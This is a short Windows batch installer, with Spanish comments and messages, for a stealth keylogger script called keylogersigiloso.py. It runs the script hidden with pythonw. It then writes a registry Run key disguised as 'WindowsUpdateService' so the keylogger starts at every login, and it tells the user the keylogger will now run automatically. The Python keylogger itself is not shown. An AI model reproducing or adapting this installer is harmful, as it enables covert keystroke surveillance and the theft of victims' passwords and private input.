@echo off
echo Instalando sistema stealth...
timeout 2 >nul

:: Verificar que el archivo Python existe
if not exist "keylogersigiloso.py" (
    echo ERROR: No se encuentra keylogersigiloso.py
    pause
    exit
)

:: Ejecutar sin ventana
start /B pythonw "keylogersigiloso.py"

:: Agregar al inicio
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdateService" /t REG_SZ /d "pythonw \"%~dp0keylogersigiloso.py\"" /f >nul 2>&1

echo Sistema instalado correctamente.
echo El keylogger se iniciara automaticamente.
echo Combinacion de salida: CTRL + SHIFT + ALT + X
timeout 5 >nul